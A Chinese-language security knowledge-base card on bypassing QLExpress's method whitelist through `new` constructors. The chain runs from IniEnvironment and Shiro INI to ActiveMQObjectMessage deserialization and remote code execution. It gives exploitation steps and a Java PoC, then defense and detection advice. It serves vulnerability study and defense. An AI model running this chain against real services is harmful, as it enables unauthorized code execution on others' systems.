---
id: web-java-expression-qlexpress-new-constructor-ini-environment-rce
title: QLExpress 方法白名单绕过：`new` 构造器不受方法级安全策略约束，实例化 IniEnvironment 注入 Shiro INI 完成二次反序列化 RCE
type: scenario
domain: web
path: web/java/expression
technique: qlexpress-new-constructor-bypass-ini-environment-shiro-ini-second-deserialization
tags:
- java
- qlexpress
- expression-injection
- sandbox-bypass
- whitelist-bypass
- constructor
- shiro
- activemq
- deserialization
- gadget
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1173
  verified_at: '2026-12-13T16:33:43+08:00'
  notes: 已对照原文全文及2张图核对：方法白名单下new构造器绕过、IniEnvironment+Shiro INI+ActiveMQObjectMessage getObject二次反序列化链与原文一致；依赖版本仅为测试环境未填affected_versions；与本批相关卡属不同入口非重复
url: /docs/web/java/expression/web-java-expression-qlexpress-new-constructor-ini-environment-rce/
draft: false
kb_aliases:
- QLExpress new 构造器绕过
- QLExpress 构造方法沙箱绕过
- QLExpress 方法白名单突破
- QLExpress 表达式注入 RCE
- IniEnvironment 注入
- Shiro INI 装配器
- ActiveMQObjectMessage getObject 二次反序列化
- trustAllPackages 反序列化
---

## 一句话结论

当应用用 QLExpress 求值不可信表达式，并且只做了“方法级”防护（`QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true)` + `setSecureMethods` 仅放行 `java.lang.Integer.valueOf`）时，表达式里的 `new 全限定类名(参数)` 仍不受方法白/黑名单约束：QLExpress 的构造器检查只看独立的构造器名单（默认仅 `ProcessBuilder`、`Socket`、`Desktop`、`PropertyResourceBundle`）。于是可 `new org.apache.activemq.shiro.env.IniEnvironment("<INI 文本>")`，让构造器内部把攻击者 INI 当 Shiro 配置解析：按 JavaBean 规则实例化 `ActiveMQObjectMessage` + `ByteSequence`、把 Base64 文本解码进 `content`、置 `trustAllPackages=true`，最后用 `object.a=1` 的属性路径触发 `getObject()` 二次反序列化（CommonsBeanutils1），完成 RCE。

## 原理

- **QLExpress 把“方法”和“构造器”的安全检查分开**（3.3.x 源码）：
  - 方法调用：`OperatorMethod` 在反射调用前执行 `QLExpressRunStrategy.assertSecurityRiskMethod(method)`。`SECURE_METHOD_LIST`（即 `setSecureMethods` 设置的集合）非空时黑名单失效，只有名单内方法可调，例如只留 `java.lang.Integer.valueOf`。
  - 构造器调用：`OperatorNew.executeInner` 先 `ExpressUtil.findConstructorWithCache` 找构造器，再执行 `assertSecurityRiskConstructor(c)`，通过后 `c.newInstance(objs)`。该断言只看 `SECURE_CONSTRUCTOR_LIST`（为空时忽略）和 `SECURE_RISK_CONSTRUCTOR_LIST`（静态块默认只加入 `java.lang.ProcessBuilder`、`java.net.Socket`、`java.awt.Desktop`、`java.util.PropertyResourceBundle`）。
  - `setSecureMethods` 不会填充构造器名单，因此“只允许 Integer.valueOf”只锁住了方法维度，其余 classpath 类的构造器默认全部放行；`new` 的类名可写全限定名，参数是普通表达式（字符串字面量合法），整条路径不出现任何被白名单限制的方法调用。
- **构造器即进入点**：`IniEnvironment` 是 activemq-shiro 模块自带的类，构造器 `IniEnvironment(String iniConfig)` 会 `new Ini().load(iniConfig)` 后解析 `[main]` 段——把一段字符串当作 Shiro INI 配置执行。
- **Shiro INI 是通用 JavaBean 装配器**（Shiro 1.x `ReflectionBuilder`，位于 shiro-config-ogdl）：
  - `id=全限定类名` → 反射调用 public 无参构造器实例化对象；
  - `id.prop=value` → 经 `BeanUtilsBean.setProperty` 调对应 setter，并按 setter 参数类型转换；
  - byte[] 类型属性走 `toBytes`：值以 `0x` 开头按 Hex 解码，否则按 **Base64** 解码——所以序列化字节流可以以 Base64 文本直接填入 `ByteSequence.data`；
  - `id.prop=$other` → 引用先前已定义对象；
  - `a.b=value` 这类嵌套属性路径由 BeanUtils 解析：先调用 `getA()` 取得子对象，再对子对象调用 setter——**getter 的只读副作用会被强制触发**，即使随后 set 失败也不影响已发生的副作用。
- **把 INI 装配器接到反序列化 sink**：
  - `ActiveMQObjectMessage` 继承 `Message` 的 `setContent(ByteSequence)`，自身有 `setTrustAllPackages(boolean)`；`ByteSequence` 有 `setData(byte[])`、`setLength(int)`、`setOffset(int)`。
  - INI 中先建 `ByteSequence`（data=Base64 序列化数据、length 不小于所需字节数），再 `message.content=$byteSequence`、`message.trustAllPackages=true`。
  - 最后一行 `message.object.a=1`：BeanUtils 解析嵌套路径时先调用 `getObject()`。`getObject()` 在 `object == null && content != null` 时用 `ClassLoadingAwareObjectInputStream` 对 content 反序列化；`trustAllPackages=true` 关闭包白名单。readObject 读完所需字节即返回，不要求读到流尾，所以 length 略大于实际数据也无碍（小于所需字节数才会截断失败）。
  - 目标 classpath 有可用原生链（如 commons-beanutils + commons-collections 的 CommonsBeanutils1：PriorityQueue + BeanComparator + TemplatesImpl）时，反序列化即命令执行。
- **为什么算“白名单突破”**：表达式层面确实没有调用任何白名单外的方法（甚至可以一个方法都不调）；危险动作全部发生在构造器进入的 Java 代码（Shiro INI 解析、JavaBean 反射、ActiveMQ getter）里，沙箱策略只看到一个不在构造器黑名单中的 `new`。

## 触发条件

- 应用把不可信输入交给 QLExpress `ExpressRunner.execute` 求值，且表达式允许 `new` 与全限定类名（默认语法即可）。
- 防护只覆盖方法维度：配置了 `setForbidInvokeSecurityRiskMethods(true)`/`setSecureMethods(...)`（或只配了方法黑名单），但没有用 `addSecureConstructor` 把构造器清单设为白名单模式，也没有把目标构造器类显式加入风险构造器列表。
- classpath 同时存在：activemq-shiro 的 `IniEnvironment`、Shiro 1.x（shiro-config-ogdl 的 `ReflectionBuilder`）、activemq-client（`ActiveMQObjectMessage`/`ByteSequence`），以及一条可用的原生反序列化 gadget（如 commons-beanutils + commons-collections 的 CB1）。
- 反序列化 gadget 与目标 JDK 版本匹配（TemplatesImpl 链在 JDK 8 等环境可用）。

## 利用步骤

1. 确认表达式入口与策略：入参编码（示例 handler 先 Base64 解码请求体）、方法黑/白名单内容、是否配置构造器白名单；先用 `new java.util.Date()` 之类无害表达式验证构造器通道可用。
2. 探测 classpath：依赖泄漏、报错栈、或直接 `new <全限定类名>(...)` 探测 `org.apache.activemq.shiro.env.IniEnvironment`、Shiro、commons-beanutils/collections 是否存在。
3. 用 ysoserial 生成 CommonsBeanutils1（PriorityQueue + BeanComparator + TemplatesImpl）序列化字节，做 Base64 编码，得到 cbBase64 与解码后字节数 cbLen。
4. 拼 Shiro INI 文本：定义 `ByteSequence`（`data=cbBase64`、`length=cbLen` 或不小于所需字节数）、定义 `ActiveMQObjectMessage` 并 `content=$bs`、`trustAllPackages=true`，最后 `object.a=1` 触发行必须放在 content/trustAllPackages 之后。
5. 把 INI 文本作为字符串字面量嵌入 `new org.apache.activemq.shiro.env.IniEnvironment("...")`，按入口编码提交；`getObject()` 反序列化 content，命令执行。
6. 失败时排查：INI 行顺序、Base64 是否合法、length 是否小于所需字节数、gadget 与 beanutils/JDK 版本是否匹配、`trustAllPackages` 是否在触发行之前生效。

## PoC

```java
// 目标沙箱：仅允许调用 Integer.valueOf，表达式仍可用 new 构造器
ExpressRunner runner = new ExpressRunner();
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
Set<String> secureMethods = new HashSet<>();
secureMethods.add("java.lang.Integer.valueOf");
QLExpressRunStrategy.setSecureMethods(secureMethods);

// cbBase64：ysoserial CommonsBeanutils1 序列化数据的 Base64（原始字节以 aced0005 开头）
// cbLen：Base64 解码后的字节数，赋给 ByteSequence.length（不小于 readObject 所需字节即可）
String ini = "[main]\n"
    + "msg=org.apache.activemq.command.ActiveMQObjectMessage\n"
    + "bs=org.apache.activemq.util.ByteSequence\n"
    + "bs.data=" + cbBase64 + "\n"          // ReflectionBuilder 对 byte[] 属性做 Base64 解码
    + "bs.length=" + cbLen + "\n"
    + "msg.content=$bs\n"
    + "msg.trustAllPackages=true\n"
    + "msg.object.a=1";                     // 嵌套属性路径先调 getObject() 触发反序列化

String expr = "new org.apache.activemq.shiro.env.IniEnvironment(\"" + ini + "\")";
runner.execute(expr, new DefaultContext<String, Object>(), null, false, false);
```

说明：原文表达式按入口做了外层 Base64（服务端解码后执行），上述为解码后的核心表达式；原文用该链在方法白名单（仅 Integer.valueOf）下弹出计算器，依赖清单含 QLExpress 3.3.3、activemq 5.16.1（含 activemq-shiro）、shiro 1.7.0、commons-beanutils 1.9.4、commons-collections 3.2.2。未在本机复现。

## 变体与关联

- 同一 QLExpress 场景的属性 setter/getter 路线见 [[web-java-expression-qlexpress-property-setter-getter-jndi-gadget]]（只靠 `obj.prop=value` 打 JNDI，且指出纯属性语法无法构造 `ActiveMQObjectMessage` 所需的 byte[] content）；本卡是**构造器维度**的绕过，用 `new` 进入 INI 装配器后补上了这条链。
- 同一 `IniEnvironment` + Shiro INI + `ActiveMQObjectMessage.getObject` gadget 在 OpenWire 单 String 构造方法入口下的版本见 [[web-java-deserialization-activemq-46604-intranet-ini-environment-getter-setter]]；本卡的可复用点是“任何允许 `new` 的表达式/脚本入口都能复用该 gadget”。
- 变体入口：其他只限制方法调用的表达式/规则引擎（语法允许 `new`/类实例化）同样适用；`IniEnvironment` 也可换成任意“单 String 构造参数 + 内部解析/反射”的类。
- 变体 sink：INI 内还可接 `BasicDataSource.getConnection()`（BCEL）等其他 getter/setter 触发点；取决于 classpath。
- 边界：配置了构造器白名单（`addSecureConstructor`/`SECURE_CONSTRUCTOR_LIST`）或把类加入风险构造器列表、QLExpress 升级并在沙箱模式禁用类实例化、移除 activemq-shiro/Shiro/gadget 依赖、反序列化加 ObjectInputFilter 时链断。

## 检测与防御

- 表达式引擎侧：不要把方法白名单当作完整沙箱。QLExpress 需要同时约束类维度——用 `addSecureConstructor` 把构造器设为白名单模式、把 `IniEnvironment` 等“构造器带副作用”的类加入风险列表，或启用更严格的沙箱/类白名单（`setCompileWhiteCheckerList`）并禁止业务不需要的 `new`/`import`；仅 `setForbidInvokeSecurityRiskConstructors(true)` 不够，因为默认风险构造器列表只有 ProcessBuilder/Socket/Desktop/PropertyResourceBundle。
- 依赖侧：表达式求值服务不应携带 activemq-shiro、Shiro 配置模块、ActiveMQ 客户端与反序列化 gadget；最小化 classpath。
- 反序列化侧：禁止 `trustAllPackages=true`，`ClassLoadingAwareObjectInputStream` 保持包白名单；禁用 JDK 原生反序列化或配置 ObjectInputFilter。
- 检测：表达式中出现 `new <全限定类名>(` 且参数为超长字符串、`[main]`、`$引用`、`ActiveMQObjectMessage`、`ByteSequence`、`trustAllPackages`、`IniEnvironment` 等特征串；QLExpress 进程内 `ReflectionBuilder`/`ClassLoadingAwareObjectInputStream.readObject` 调用栈与外连/命令执行行为。
